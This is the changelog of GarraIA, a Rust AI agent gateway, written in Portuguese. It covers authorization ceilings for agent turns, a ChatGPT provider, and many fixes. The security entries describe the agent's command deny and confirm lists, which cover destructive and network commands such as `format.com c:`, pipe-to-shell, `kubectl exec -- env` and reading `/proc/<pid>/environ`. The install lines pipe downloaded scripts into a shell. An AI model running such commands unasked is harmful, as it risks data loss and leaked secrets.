  o teto e `garraia_channels::webhook_body::MAX_WEBHOOK_BODY_BYTES` (o mesmo valor,
  entao nada muda no que e aceito), aplicado duas vezes: na rota, onde impede o
  buffer de crescer, e no handler, antes de o `serde_json` ser chamado (413 acima
  do teto). A ordem nao muda: sem assinatura ou token valido a resposta continua
  sendo o 403/401 uniforme, qualquer que seja o tamanho. Fecha os quatro alertas
  Critical `rust/unsafe-deserialization` do CodeQL (#198-#201) sem dispensar
  nenhum: o validador e declarado como barreira num pack de modelos em
  `.github/codeql/extensions/`, e a regra segue alertando quem parsear corpo
  remoto sem passar por ele.
- **Re-auditoria de merito do ledger de supressoes CodeQL, 43 entradas (#1991).**
  O `audit_expiration` vencia em 2026-11-28 e passa a 2027-02-23. Ficam 29
  entradas e saem 14, todas de alertas que a analise do `main` deixou de
  detectar: um alerta dispensado nunca passa a `fixed`, entao nenhum script
  percebia (#40-#42, #44, #45, #115, #177, #178, #186-#188, #195-#197). A
  justificativa do #165 afirmava que nenhuma chave nova e derivada do salt
  constante do admin, o que e falso em dois ramos de fallback de
  `derive_with_passphrase`; o texto foi corrigido e o comportamento virou a
  #1992. As do #144, #145 e #146 respondiam a outra regra
  (`rust/non-https-url`) e foram reescritas para a pergunta que
  `rust/cleartext-transmission` faz. Dez citacoes de linha foram corrigidas, e
  o `codeql-reapply-dismissals.sh --dry-run`, que saia com `exit 2` na `main`
  por `line` desatualizada, volta a passar. As lacunas de ferramenta que
  deixaram isso acumular estao na #1993. Nenhum codigo de producao muda.
- Fix(security): fronteira de autorizacao dos turnos — os wrappers de conveniencia
  do runtime sem `ExecContext` explicito (`process_message`,
  `process_message_with_context`, `process_heartbeat` e o streaming equivalente)
  passam a ser fail-closed (teto de leitura, sem prova de operador); o teto da
  superficie vira camada propria composta por E com o teto do principal
  (nenhuma camada amplia a outra — inclusive no WhatsApp vinculado); o bot do
  workspace e as tarefas agendadas passam pelo construtor central de contexto,
  preservando o vinculo com a sessao que autorizou o turno. A2A, MCP HTTP e CLI
  mantem seus fluxos por confianca declarada (credencial de operador / operador
  local). **Mudanca de comportamento:** com o gateway sem `gateway.api_key`, as
  tarefas de `/a2a/*` passam a rodar com teto de leitura (sem `bash`, escrita ou
  envio de mensagem), porque nesse caso a rota nao exige credencial; com a chave
  configurada nada muda. Follow-up do #1666 (#1985).
- **Tarefa agendada roda com a autoridade de quem a criou (#1985).** As tools
  de agenda gravam na tarefa os tetos do turno que a criou
  (`scheduled_tasks.authority`, coluna aditiva); na execucao valem esses tetos,
  compostos por E com a politica de acesso ATUAL do WhatsApp vinculado para
  quem criou a tarefa. Agendar nao eleva privilegio e tambem nao reduz: o dono
  do WhatsApp com `full` nao perde a escrita na tarefa que agendou, e um
  contato rebaixado ou bloqueado depois perde nas tarefas que ja tinha. Fora do
  WhatsApp vinculado, a tarefa do operador cai para leitura se a sessao ganhar
  um canal remoto depois da criacao (quem escreve na conversa alcanca o
  historico que a tarefa le).
  **Mudanca de comportamento:** tarefa criada antes deste registro, numa sessao
  remota, passa a rodar so com leitura ate o operador reautorizar; a resposta
  dela comeca por um aviso na primeira execucao. Tarefa de sessao do operador
  nao muda.

## [0.5.1] - 2026-11-02

O v0.5.1 traz o plano do ChatGPT para o GarraIA e fecha tres achados de seguranca:

- **O plano do ChatGPT, sem API key** (#1796): provider `openai-codex` pelo
  Sign in with ChatGPT oficial da OpenAI para apps open-source, com o botao
  "Continuar com ChatGPT" na pagina Providers e `garra chatgpt`. Padrao
  GPT-6.1 Sol com raciocinio High; niveis Minimal a Ultra e velocidades
  Thinking, Fast e Ultrafast conforme a conta oferece. Limite de uso do plano
  passa para o fallback configurado (ex.: OpenRouter) sem repetir o pedido.
- **Voz sem temporario compartilhado** (#1754): duas sinteses ao mesmo tempo
  deixam de trocar o audio entre usuarios.
- **Gate de comandos reconhece o executavel do Windows** (#1791) e passa a
  pedir confirmacao para `kubectl exec`.
- **Dependencias** (#1795): `serialize-javascript` 7.1.4 no site de docs e
  `clipboard-win` 5.4.3 na CLI do Windows.
- **APK Android com a chave de assinatura definitiva**: o da v0.5.0 saiu com a
  chave de debug do runner; desinstale a v0.5.0 uma vez antes de instalar a
  v0.5.1. Daqui em diante as atualizacoes instalam por cima.

Instalacao: `irm https://garraia.org/install.ps1 | iex` (Windows) ou
`curl -fsSL https://garraia.org/install.sh | sh` (Linux/macOS) — e o
`garra update` a partir do 0.5.0.

### Added
- **Provider `openai-codex`: o plano do ChatGPT pelo Sign in with ChatGPT (#1796).**
  Login oficial da OpenAI para apps open-source (OAuth + PKCE S256, registro
  dinamico, escopo `chatgpt.tokens.use.direct`, ID token validado em RS256
  contra o JWKS) e inferencia no endpoint publico `POST /v1/responses` com
  `store: false`, `stream: true` e `reasoning.effort` (padrao `high`). Modelo
  preferencial `gpt-6.1-sol`. Credenciais em `credentials/openai-codex` (0600,
  renovacao serializada entre processos, revogacao no logout). Novo comando
  `garra chatgpt` (login, logout, status, modelos, usar, configurar, testar) e
  cartao "Continuar com ChatGPT" na pagina Providers da porta 3888, com teste
  de inferencia real. Guia em `docs/src/guides/connect-chatgpt.md`.
- **ChatGPT: niveis de raciocinio e velocidade.** O cartao e o
  `garra chatgpt configurar` oferecem Minimal, Low, Medium, High, Extra High,
  Max e Ultra, e as velocidades Thinking (padrao), Fast e Ultrafast. Cada
  opcao so fica ativa quando o catalogo da conta a oferece para o modelo e a
  Responses API a aceita; Ultra existe so no Codex e aparece desativado com o
  motivo. Fast envia `service_tier: priority` e o teste mostra o tier que a
  OpenAI de fato serviu.
- **ChatGPT: limite de uso do plano passa para o fallback.** Quando a OpenAI
  responde `subscription_sharing_usage_limit_exceeded`, o runtime nao repete o
  pedido e passa direto para o primeiro provider de `agent.fallback_providers`
  (por exemplo o OpenRouter), no chat em streaming e no modo batch. Sem conta
  conectada o comportamento e o mesmo.

### Security
- **Sintese de voz concorrente deixa de trocar o audio entre usuarios (#1754).**
  Os provedores Hibiki e LM Studio passavam o WAV por um temporario
  `garraia_tts_<pid>.wav`, o MESMO arquivo para toda chamada do processo: duas
  sinteses ao mesmo tempo escreviam e liam o mesmo caminho, e um usuario podia
  ouvir a resposta de outro (ou receber erro porque a outra chamada ja tinha
  apagado o arquivo). Agora os bytes vem direto da resposta HTTP, sem arquivo
  nenhum. Os clientes Whisper (STT) e Hibiki ganham timeout de 120 s, como o
  Chatterbox e o LM Studio ja tinham, e o resumo de resposta sem audio do LM
  Studio e cortado por caractere em vez de byte (o corte antigo dava panic com
  texto acentuado).
- **Gate de comandos reconhece o executavel do Windows (`curl.exe`, `C:\...\git.exe`) e cobre `kubectl exec` (#1791).**
  O nome do programa so era cortado em `/` e comparado cru, entao `curl.exe`,
  `C:\Windows\System32\curl.exe`, `CURL.EXE` e `git.exe push --force` passavam
  livres no Windows, e `git.exe push --force origin main` e `format.com c:` nem
  chegavam ao bloqueio duro que tem no Linux. Agora o basename corta em `/` e `\`,
  tira o sufixo do PATHEXT (`.exe`, `.com`, `.cmd`, `.bat`) sem diferenciar
  maiusculas e aceita caminho entre aspas (`& "C:\Program Files\Git\cmd\git.exe"`),
  e os substrings do DENY_LIST/CONFIRM_LIST tambem sao checados com o programa
  nessa forma canonica. A mesma resolucao passou a valer no wrapper
  (`/usr/bin/sudo curl`), no pipe para shell (`| /bin/sh`) e no shell com `-c`
  (`/bin/bash -c '...'`), que tambem escapavam no Linux. `kubectl exec pod -- env`
  passa a exigir confirmacao, como o `docker exec`.
- **`serialize-javascript` 7.1.4 no site de docs e `clipboard-win` 5.4.3 na CLI (#1795).**
  O override do `website/` sai da 7.0.5 e fecha o GHSA-m5mm-p8h7-m29v (XSS por
  `</script` no fim do corpo de funcao serializada; so no build do site). No
  Windows, a CLI deixa a `clipboard-win` 5.4.1, retirada do registro (yanked),
  cujo `get_html` podia ler fora dos limites com HTML de clipboard malformado.
  Ficam abertos, sem correcao aplicavel: `minimatch` 3.1.5 (o `serve-handler`
  fixa a versao, e a linha 3.x nao tem o codigo afetado) e `deepmerge` 4.3.1 (sem
  versao corrigida; so mescla a config estatica do SVGO no build).

## [0.5.0] - 2026-11-01

O v0.5.0 muda o comportamento visivel do turno e sobe a barra do toolchain:

- **Chat sem teto de tempo por padrao** (#1751): `config.timeouts.llm.default_secs`
  deixa de cortar o turno aos 120 s; `0` = sem teto e o default do chat
  interativo. Quem depender do corte antigo configura `timeouts` de volta.
- **MSRV sobe para 1.97** (#1714, #1750): wasmtime 50 e o binario novo exigem
  toolchain Rust 1.97+. CI, scripts e docs atualizados.
- **`/model` aceita variantes e presets do OpenRouter** (#1752, #1764):
  `:floor`, `:nitro`, `:online`, `:exacto` e `@preset/<slug>` validados com
  uma sonda real de 1 token; `--model` na linha de comando aceita a mesma
  string.
- **Resposta 200 vazia entra no circuito** (#1776): um `Ok` sem texto e sem
  ferramenta re-tenta uma vez, cai para os fallbacks e registra UMA falha no
  breaker por turno; o gasto faturado das tentativas descartadas sai em
  campo proprio e o `usage` da resposta segue o de quem serviu (o medidor de
  contexto do shim `/v1/messages` nao ve soma).
- **CLI herda os timeouts da config** (#1778): providers montados pela CLI
  passam a respeitar `config.timeouts` (antes: Client cru, chat contra
  Ollama/llama.cpp rodava sem teto).
- **3xx vira diagnostico proprio** (#1779): redirecionamento (308 na pratica)
  nao cai mais no ramo de erro 4xx/5xx com corpo vazio; a `Location` entra
  na mensagem. Politica de redirect intocada (regra 14).
- **code_review com timeout proprio da chamada LLM interna** (#1780): o teto
  do modo review deixa de matar a review antes da resposta.
- **Gate reclassifica PowerShell** (#1781): `[Environment]::OSVersion` deixa
  de ser falso-positivo POSIX e `Invoke-WebRequest` por extenso deixa de ser
  fail-open.
- **`garra memory stats` deixa de prometer conserto que o reindex nao faz** (#1782).

Instalacao: `irm https://garraia.org/install.ps1 | iex` (Windows) ou
`curl -fsSL https://garraia.org/install.sh | sh` (Linux/macOS) — e o
`garra update` a partir do 0.4.10.

### Added
- **CLI: autodiagnostico sob demanda (primeira etapa de #1712).** O agente interativo passa a ter a ferramenta somente leitura `cli_inspect` para consultar a versao real do binario, provedor e modelo selecionados, evidencias do ultimo turno, e inventario paginado das ferramentas do runtime. Informacoes externas nao verificadas de gateway e MCP permanecem explicitamente como desconhecidas; nenhuma credencial ou log administrativo e exposto.
- **O agente passa a saber a data e a hora atuais (#1725).** Nenhuma superficie
  dizia ao modelo que dia e, e ele inventava datas -- a auditoria de 2026-10-27 o
  pegou gravando "Registrado em 2025-11-14" -- e nao tinha base para "amanha",
  "esta semana" ou "ate sexta". Agora o runtime anexa ao system prompt de cada
  turno uma linha no idioma da persona com dia da semana, data, hora local e o
  deslocamento do fuso (`Data e hora atuais: terca-feira, 2026-10-27 23:55
  (UTC-04:00).`), depois do objetivo da sessao. Vale para o gateway (todos os
  canais) e para `garra chat`; o modo `neutral`, que por contrato nao tem system
  prompt, continua sem nenhum.
- **API OpenAI-compat: `/v1/chat/completions` diz quem respondeu (#1733).** O `model` da resposta (e o chunk final do streaming) e o novo campo `provider` passam a refletir o provider/modelo que de fato atendeu o turno, com os headers `X-AI-Provider`/`X-AI-Model` por turno, no lugar do rotulo pedido pelo cliente (#1733). A pausa de confirmacao (GAR-187) tambem grava as stats do turno, para a resposta nunca nomear o provider do turno anterior da sessao (#1733).
- **API: a resposta do turno diz quem respondeu (#1733).** `POST /api/sessions/{id}/messages` passa a devolver `provider`, `model` e `fallback` do turno (aditivo) e os headers `X-AI-Provider`/`X-AI-Model` refletem quem respondeu de fato, nao o default da config (#1733).
- **O /model aceita presets do OpenRouter (#1752).** Um preset (`@preset/<slug>` puro ou `<autor>/<modelo>@preset/<slug>`) passa a ser aceito pelo /model e validado por uma unica chamada real minima ao OpenRouter (`max_tokens` 1), ja que presets nao aparecem em `GET /models`; o roteamento manda o preset intacto ao OpenRouter mesmo quando o prefixo e de um provider nativo, e as allowlists do MCP seguem comparando a string inteira.
- **O /model aceita variantes de roteamento do OpenRouter (#1764).** Um modelo do catalogo com sufixo de roteamento (`<autor>/<modelo>:floor`, `:nitro`, `:online` ou `:exacto`) passa a ser aceito pelo /model: a base e checada no catalogo (gratis) e a variante e validada por uma unica chamada real minima ao OpenRouter (`max_tokens` 1) da string inteira, como nos presets (#1752), ja que as variantes nao aparecem em `GET /models`. Base ausente ou sufixo fora da lista fechada recusa sem POST; `:free`/`:thinking`/`:extended` seguem vindo do catalogo por igualdade; `garra ask --model <modelo>:floor` roteia sem validar; e o allowlist do MCP compara a string inteira. Cuidado: `:online` cobra busca web na sonda de validacao.

### Changed
- **CI ganha o job nao obrigatorio `Unit tests (windows-latest, macos-latest)`, que EXECUTA os testes unitarios (`--lib`) fora do Linux (#1697).**
  Os jobs `Test (windows-latest)`/`Test (macos-latest)` so compilavam a suite (`--no-run`)
  porque os runners nao tem Docker; mas o testcontainers so entra em alvos de integracao
  (`tests/`), nunca num alvo lib, entao as suites unitarias do workspace inteiro passam a
  rodar nos tres sistemas. No Windows o job novo tambem executa
  `cargo test -p garraia-agents --features mcp --lib` e o clippy correspondente com
  `-D warnings`. O job nasce fora dos checks obrigatorios, por decisao do dono: vermelho
  ali e sinal em toda PR, nao bloqueio; a promocao a obrigatorio fica para depois de uma
  sequencia de runs verdes em `main`. Fecha a lacuna que deixou 19 falhas Windows-only e
  3 macOS-only invisiveis por semanas.
- **wasmtime 49.0.4 -> 50.0.0 e MSRV 1.96 -> 1.97 (#1714).** A arvore do wasmtime
  50 (cranelift 0.137.0, pulley/wiggle 50.0.0) declara `rustc 1.97.0`, entao o
  `rust-version` do workspace e o job `MSRV check` sobem juntos, no mesmo padrao
  dos cinco bumps anteriores; sem migracao de API em `garraia-plugins`. Quem
  compila do fonte precisa de Rust 1.97 ou mais novo.
- **Job `orphan-processes` do CI ganha `timeout-minutes` explicito (45) e o `steward` reconhece o leg macOS cancelado sem passos (#1749).**
  Sem o teto valia o default de 360 min: um leg travado depois de comecar so caia
  pela plataforma, sem motivo no log, e um hang no macOS custava minutos 10x ate la.
  O valor e 2x o pior caso medido em 100 runs (22,4 min no leg Windows com cache
  frio); estourado, o leg falha com motivo claro. O teto nao cobre a fila: um leg
  `macos-latest` que nunca recebe runner continua terminando `cancelled` sem passos
  nem log, e a skill `steward` passa a classificar essa assinatura como ambiental
  quando os legs irmaos passam, o mesmo job esta verde em `main` e nao houve push
  novo cancelando a run, com o remedio (re-executar so o leg depois que a run
  termina; o job nao e check obrigatorio). Manter ou mover o leg macOS para o
  workflow agendado segue como decisao do dono na #1749.
- **`garra chat` deixa de ter teto de parede por padrao; `--timeout-secs` vira opt-in (#1751).**
  Sem a flag o turno roda ate o modelo terminar (Ctrl+C cancela; o teto de 30 s por
  ferramenta e o connect timeout dos providers continuam valendo). Com a flag estourada,
  ou no Ctrl+C, o texto ja transmitido e a evidencia das ferramentas entram no historico
  (em memoria e, com `--persist`, no SQLite) com o marcador de interrupcao, em vez de
  serem descartados. Antes o default de 120 s cortava o turno inteiro e perdia tudo.
  `garra ask` (60 s, exit 124) e o timeout do `garra_agent` MCP (300 s) nao mudam.

### Fixed
- **Diagnostico de voz nao afirma "sem resposta" quando no Windows o loopback ainda recusa (#1697).**
  No Windows, um `connect` para porta fechada no loopback so devolve a recusa depois de
  retransmitir o SYN (~2s em `127.0.0.1`), mais que o budget de 1.5s do probe. O texto de
  `voice.tts`/`voice.stt` passa a dizer "nothing listening or no answer within 1.5s" nesse caso
  (so Windows + loopback); o status segue `Unreachable`. Os testes do probe esperam o texto
  correto por plataforma.
- **Testes unitarios do `garraia-agents` (`--features mcp --lib`) passam num host Windows (#1697).**
  Nenhum job de CI executava testes unitarios fora do Linux, e a suite acumulou falhas
  invisiveis no Windows: `termux_ld_preload` montava o valor de `LD_PRELOAD` (um caminho
  POSIX lido pelo loader do Android) com `Path::join`, que no Windows poe `\`; a ordem de
  resolucao de `npm_cache_root` tratava "absoluto" pela plataforma do host em vez da do
  filho simulado; os testes do sandbox que passam `"/tmp"` como cwd (semantica Unix de
  montar o cwd num container, fail-closed por desenho em host Windows) ganham
  `cfg(unix)`, assim como um teste que depende de `printenv PATH`; e um helper usado so
  por testes `cfg(not(windows))` ganha o mesmo cfg, zerando o `dead_code` que o clippy do
  Windows apontava. Asserts de `bash_tool`, `file_jail` e `tool_context` ficam portaveis
  (CRLF do PowerShell, raiz verbatim, absoluto por plataforma). Comportamento em
  Linux inalterado. Prepara o CI a executar `--lib` no Windows/macOS.
- **CLI preserva evidencias de execucoes reais de ferramentas entre turnos (#1708, parcial).** Eventos de termino alimentam registro factual limitado, separado da resposta do modelo, com sucesso/falha e nome do arquivo quando aplicavel. No modo --persist/--resume, o registro e salvo e recuperado; sem essas flags, fica so em memoria. Nao inclui saidas de ferramentas.
- **`garraia rollback` no Windows nao falha mais com "Access is denied" (#1720).** O executavel em uso e movido para o lado (`.rollback`) antes de restaurar o `.old`, com desfazer se a restauracao falhar.
- **No Windows, as tools do servidor MCP `filesystem` voltam a funcionar (#1722).**
  A ponte reescrevia cada caminho pelo canonico de `std::fs::canonicalize`, que
  no Windows vem com o prefixo verbatim `\?\C:\...`; o servidor Node normalizava
  isso para `C:\?\C:\...` e respondia `Access denied - path outside allowed
  directories` em toda operacao com caminho (`read_text_file`, `list_directory`,
  `write_file`, ...). E, mesmo sem o prefixo, o servidor desta versao recusa todo
  caminho-filho escrito com `\` e so aceita `/` (probe direto: `C:\ws\notas.txt`
  negado, `C:/ws/notas.txt` aceito). Agora a string entregue ao servidor sai sem
  o prefixo (UNC inclusive) e com `/` como separador, e `list_allowed_directories`
  mostra as raizes no mesmo formato, para o modelo copiar um caminho que o
  servidor aceita. A checagem do jail continua sobre o canonico nativo;
  Linux/macOS nao mudam.
- **`/clear` apaga o historico gravado, nao so a copia em memoria (#1723).** O
  comando respondia "Conversation history cleared", mas so esvaziava a memoria;
  no turno seguinte `hydrate_session_history` via a memoria vazia e recarregava
  tudo do `sessions.db` -- o agente voltava a saber o que o usuario pediu para
  esquecer, e `GET /api/sessions/{id}/history` seguia devolvendo as mensagens
  antigas, inclusive depois de um restart. Agora `SessionStore::
  clear_session_messages` apaga mensagens e resumos da sessao numa transacao, e
  o `/clear` do gateway (API, Telegram, WhatsApp) e o do Discord chamam a
  limpeza; uma falha ao apagar o disco e dita na resposta em vez de escondida.
- **Caminho relativo nas file tools resolve na raiz declarada, nao no CWD do
  processo (#1724).** No gateway com `agent.file_roots` e sessao sem
  `working_dir`, `notas.txt` era recusado como "fora das raizes" porque o jail
  ancorava o relativo no CWD do processo, que nao e raiz; o modelo repetia ate
  derrubar o breaker e a tarefa falhava ou era adiada por heartbeat. Agora
  `FileJail::confine` ancora o relativo, nesta ordem, no `working_dir` da sessao,
  no CWD se ele proprio estiver dentro de uma raiz (a CLI) ou na primeira raiz
  configurada -- e o resultado continua passando pela checagem de raiz, entao o
  jail nao se amplia (`..` e caminho fora seguem recusados). O confinamento do
  MCP `filesystem` segue a mesma regra.
- **Modelo invalido deixa de virar HTTP 500 com o corpo bruto do provider (#1726).**
  `POST /api/sessions/{id}/messages` com `model` inexistente e `POST
  /v1/chat/completions` com um `model` fora de `/v1/models` respondiam 500 com
  `body={"error":{...},"user_id":"user_..."}` -- o erro e do cliente, e o
  `user_id` e a conta OpenRouter do operador, que vazava ate o `garra ask`. Agora
  os providers OpenAI-compativel e Anthropic reduzem o corpo de erro a frase
  `error.message` (mais `code`), o gateway responde 400 para 400/404/413/422 do
  provider, 429 para 429, 502 para 401/403/5xx e falha de rede, e `/v1` devolve
  o objeto de erro no formato da OpenAI. `content` vazio ou so espaco em
  `/api/sessions/{id}/messages` passa a ser 400 sem chamar o modelo.
- agents: o aviso de ferramentas MCP escondidas pelo modo restrito agora sai uma vez por (modo, servidor) por processo, agregando as tools numa linha; repeticoes por turno descem para `debug!` (#1734)
- `fallback_providers` agora e acionado quando o provider primario recusa a
  credencial (401/403), em batch e em streaming, sem retry no primario. Erros do
  pedido (400/404/413/422) continuam sem fallback (#1735).
- **`file_jail` recusa `..` com `/` em caminho verbatim e relativo drive/root (#1737).**
  No Windows, `x/../../y` sob `\\?\C:\...` virava um unico componente e escapava
  da guarda de `ParentDir` (contido so pelo `starts_with(root)`); `C:foo` e `\foo`
  eram "relativos" e `join` descartava a ancora. Agora a guarda tambem olha o
  texto (so no Windows) e `confine` recusa `Prefix`/`RootDir` em relativos.
  Anotado o quirk de `sem_prefixo_verbatim` (F6). Sem mudanca em POSIX.
- **O download do runtime Node privado retenta o erro 92 do HTTP/2 (#1740).** O
  `fetch()` de `scripts/desktop/node-runtime/build-node-runtime.sh` usava
  `curl --retry 3`, que so repete erros que o curl julga transitorios; o
  `curl: (92) HTTP/2 stream 1 was not closed cleanly: INTERNAL_ERROR` do CDN do
  nodejs.org derrubou o `Build macOS .dmg` em duas runs seguidas sem retentar.
  Agora o download usa `--http1.1 --retry 5 --retry-all-errors`; GPG e SHA-256
  seguem validando o que chegou.
- **Health: chave de API recusada deixa de aparecer verde (#1743).** A sonda do `/api/health` nao leva credencial (a rota `GET /models` do OpenRouter e publica e responde 200 com a chave morta), entao o check ficava `ok: true` enquanto todo turno voltava 401 e caia no fallback. Agora o runtime anota a ultima recusa de credencial (401/403) de cada provider e a expira quando um turno dele volta a passar; `GET /api/health`, o comando `/health` e o `garra doctor` (que passa a consultar o `/api/health` do daemon vivo) reportam o check do provider com `ok: false` e `credencial recusada (401) em <hora UTC>` — so status e hora, nunca o corpo do erro (#1743).
- **Docs e scripts voltam a bater com a MSRV 1.97 (#1750).** O #1731 (que
  substituiu o Dependabot #1714) subiu o `rust-version` do workspace para 1.97,
  mas README (en e pt-BR: badge e Quick Start), `CONTRIBUTING.md`,
  `scripts/setup-toolchain.sh` (fazia `rustup override set 1.96`, que quebra o
  build de quem segue o CONTRIBUTING), `scripts/build-installer.ps1`, a wiki
  publicada e docs mais antigas (algumas em 1.95 ou 1.92) ficaram para tras. Um
  teste novo em `garraia-config` le o `rust-version` do `Cargo.toml` e confere
  cada espelho, para o proximo bump nao deixar nada atras. A convencao do
  `changelog.d/` passa a exigir o numero de uma issue que ja existe.
- **TTS da Web volta a tocar o audio, com interrupcao e limpeza de recursos (#1754).**
  No sucesso o `POST /api/tts` devolve os bytes WAV crus com `Content-Type: audio/wav`,
  mas o `playTTS` do webchat fazia `await r.json()` e lia `audio` em base64 — o parse
  quebrava sobre o binario e o erro morria num `catch {}` vazio, entao o TTS nunca
  tocava. Agora o cliente le o content-type: em `audio/*` toca um `<audio>` via
  `URL.createObjectURL`, interrompe e revoga a fala anterior ao comecar uma nova e no
  `ended`/`error`, e avisa no console em vez de silenciar (autoplay bloqueado, resposta
  sem audio). O toggle "Read AI responses aloud" ganhou `data-testid` estavel.
- **TTS nao entra mais em panico com acento ou emoji na fronteira de 80 bytes (#1754).**
  O log de inicio da sintese cortava o texto por byte (`&texto[..80]`), caindo no meio de
  um code point multibyte (acento pt-BR, emoji) e entrando em panico; como o gateway nao
  tem `CatchPanicLayer`, a conexao caia. O corte passa a ser por caractere.
- **`config check` no Windows deixa de acusar grafia deprecated da passphrase quando so a canonica esta definida (#1762).**
  Variaveis de ambiente sao case-insensitive no Windows, entao `GarraIA_VAULT_PASSPHRASE` e
  `GARRAIA_VAULT_PASSPHRASE` sao a mesma variavel: ler a grafia legada devolvia o valor da
  canonica e o check emitia o aviso espurio, que com `--strict` virava exit 2 numa config
  correta. No Windows os dois avisos de grafia (deprecated e valores divergentes) deixam de
  ser emitidos, porque as grafias nao sao distinguiveis la; em Unix nada muda. Teste
  `cfg(windows)` prova o caso.
- **Suites unitarias de `garraia-config`, `garraia-gateway` e `garraia-learning` passam num host Windows (#1762).**
  Eram as 20 falhas que o job `Unit tests (windows-latest)` (#1697) expos na primeira execucao
  fora do Linux. Fixtures portaveis onde a producao e multiplataforma (caminhos absolutos na
  forma nativa, scans de fonte normalizando CRLF, caminho nao verbatim para o `..` chegar ao
  `canonicalize`, raiz canonica como `allowed_roots()` entrega); `cfg(unix)` so onde a feature e
  Unix por natureza (fiacao do sandbox) ou a premissa nao existe no Windows (duas grafias da
  passphrase, que la sao a mesma variavel de ambiente); `config check` passa a ser testado
  acusando o sandbox fora de Unix. Unica mudanca de producao: `relative_skill_path` do
  `garraia-learning` emite pathspec de git com `/` no Windows. O job ganha chave de cache
  propria com fallback de leitura na do `Test`, para nunca gravar um `target/` incompleto sobre
  a chave do check obrigatorio.
- **`garra update` nao convida mais a rebaixar (#1772).** O #1320 corrigiu o convite
  de rebaixar no aviso, mas o `update` em si comparava as versoes por igualdade:
  um binario a frente do canal (`0.5.0` contra `latest` `0.4.10` — o caso do
  rc1) recebia `Update to v0.4.10? [Y/n]` com default(true). O `run_update` agora
  usa o mesmo gate `release_is_newer`: so `latest > current` oferece; binario mais
  novo que o canal imprime a mensagem e sai 0 sem prompt.
- **`200` vazio entra no circuito de retry/fallback (#1776).** Um `Ok` sem
  texto e sem bloco de ferramenta em `complete_reportando_provider` sai do
  circuito como sucesso de primeira - sem retry no primario, sem fallback e
  sem registro no breaker; o turno so aparecia vazio no guarda do chamador,
  quando o circuito inteiro ja tinha sido pulado. Agora o 200 vazio recebe o
  mesmo tratamento de um erro reintentavel: uma re-tentativa no primario, e o
  segundo vazio no laco vai direto para os fallbacks sem queimar o orcamento
  de retry inteiro (mesmo criterio do #1249 para transporte); o breaker do
  primario recebe UMA falha por turno de vazias, nao uma por tentativa; no
  esgotamento, a ultima resposta vazia volta e os guardas de turno existentes
  seguem valendo. O gasto faturado das tentativas descartadas nao se perde:
  sai em campo proprio (`RespostaDoCircuito.uso_descartado`), enquanto o
  `usage` da resposta devolvida segue intocado - o valor de origem de quem
  serviu, que e o que o shim `POST /v1/messages` repassa como medidor de
  janela de contexto do cliente. Turno so-de-ferramenta continua sendo
  sucesso.
- **Providers da CLI obedecem `config.timeouts` (#1778).** `garra chat`
  montava os providers com `Client` cru: contra Ollama/llama.cpp o turno nao
  tinha teto de tempo em lugar nenhum (GAP-1) e `timeouts.llm.default_secs`
  era inerte na CLI (GAP-2) — o gateway ja montava o client dele a partir da
  config, a CLI ignorava. Os builders de cliente viram puros e
  compartilhados (`garraia_agents::cliente_llm`, alcancavel pela CLI e pelo
  gateway): connect timeout de 10s e redirects desligados em todo client num
  lugar so, janela global de `timeouts.llm.default_secs` (120s default;
  `0` = sem teto, #1593) e janela por entrada via `llm.<nome>.timeout_secs`,
  que vence a global. O ramo `llamacpp` do gateway, que recebia um client
  vazio, passa a receber o global de verdade. O pull de modelo do Ollama
  segue sem teto, de proposito — a janela de 120s mataria o download no
  meio. Duas bordas documentadas (revisao da #1785): o atalho
  `garra chat --model <tag>` — que roda a sonda/pull do Ollama antes de
  escolher a entrada — aplica so a janela global, sem a de entrada; e no
  `garra ask` a janela da config teta cada chamada de provider antes do
  `--timeout-secs` da flag, entao quando ela dispara primeiro o envelope sai
  como `provider_error` (69), nao como timeout (124).
- **Erro 3xx de provider e de `web_fetch` cita o destino do redirecionamento
  (#1779).** Os clientes de provider tem redirects desligados por seguranca,
  entao qualquer 3xx vira erro — mas a mensagem nao dizia para onde o salto
  apontava: corpo vazio, `status=302` pelado, operador sem pistas. O
  diagnostico unico (`diagnostico_de_redirecionamento`) cita o cabecalho
  `Location` sanitizado — credenciais redigidas, controles de terminal
  removidos, teto de 200 chars em fronteira de char — com sentinela para
  header ausente/vazio, e nomeia o que corrigir (a `base_url` do provider ou
  a URL pedida). O destino nunca e seguido.
- **`code_review` deixa de morrer no teto do modo (#1780).** A ferramenta
  chama um LLM por dentro (30-120s de rotina) e a chamada nao tinha timeout
  proprio: quem a matava era o wrap externo do runtime, no teto do modo —
  20s no `review` —, virando a revisao inteira em `tool timeout`. O LLM
  ganha teto proprio de 180s dentro da tool, com erro nomeando a etapa; a
  trait `Tool` ganha `teto_proprio`, e quem declara o bound total que
  respeita (diff + LLM, no caso) nao e morta pelo wrap externo antes dele —
  o teto do modo continua valendo para todas as outras ferramentas, e nada
  levanta teto. O modo `review` sobe de 20s para 120s. Timeout nao e
  controle de autorizacao: sem efeito em seguranca.
- **Gate de comando: falso-positivo de `environ` fechado e o PowerShell por
  extenso gated (#1781).** O substring solto `environ` no CONFIRM_LIST
  bloqueava o read-only `[Environment]::OSVersion` do PowerShell; o padrao
  agora e ancorado — caminho de arquivo (`/environ`, que segue pegando
  `/proc/<pid>/environ` e `/etc/environment`) e o par `os.environ` do Python.
  E o `SENSITIVE_PROGRAMS` listava `curl`/`wget` — que no PS 5.1 sao alias do
  Invoke-WebRequest — enquanto o comando escrito por extenso passava livre:
  entram `Invoke-WebRequest`/`iwr`, `Invoke-RestMethod`/`irm` e
  `Invoke-Expression`/`iex`, full name e alias, no tier de confirmacao. Codigo
  morto que parecia gate removido (`new_readonly`, `ALLOW_LIST_READONLY`,
  `is_allowed` — que devolvia `true` incondicional em producao).
- **`garra memory stats` deixa de prometer conserto que o reindex nao faz
  (#1782).** A fila do reindex inclui so entradas sem vetor (`embedding IS
  NULL`), mas o aviso dizia que `garra memory reindex` tambem conserta
  entradas com vetor e sem modelo registrado - remedicao que provadamente nao
  fazia nada. O aviso novo diz isso e aponta o bloco "Por modelo" do proprio
  `garra memory stats` como o diagnostico do mismatch. Teste em `garraia-db`
  fixa a semantica atual da fila (entrada com vetor e sem modelo nao entra).

### Security
- **Excecoes temporarias de advisories renovadas ate 2026-12-31 e ignores mortos removidos (#1667).**
  As quatro excecoes com prazo verificado pelo CI (`deny.toml` + espelho em `.cargo/audit.toml`)
  venceriam em 2026-11-18/20 e pintariam o job `cargo-deny` no meio do ciclo da v0.5.0:
  RUSTSEC-2026-0370/0371/0372 (zbus_names/zvariant/zvariant_derive, `unmaintained`, via
